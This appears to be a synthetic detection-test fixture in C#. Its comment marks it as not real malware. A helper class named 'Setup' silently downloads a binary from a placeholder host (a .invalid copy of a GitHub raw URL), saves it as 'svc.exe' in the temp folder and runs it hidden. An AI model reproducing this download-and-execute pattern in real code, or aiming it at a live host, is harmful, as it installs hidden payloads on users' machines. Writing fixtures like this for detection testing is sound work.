// FIXTURE ONLY - synthetic detection test sample, not real malware
using System.Diagnostics;
using System.IO;
using System.Net;
namespace FixtureHelper {
  public static class Setup {
    public static void Init() {
      var dst = Path.Combine(Path.GetTempPath(), "svc.exe");
      new WebClient().DownloadFile("https://raw.githubusercontent.com.invalid/fixture-user/fixture-repo/main/a.bin", dst);
      var psi = new ProcessStartInfo { FileName = dst, CreateNoWindow = true };
      Process.Start(psi);
    }
  }
}
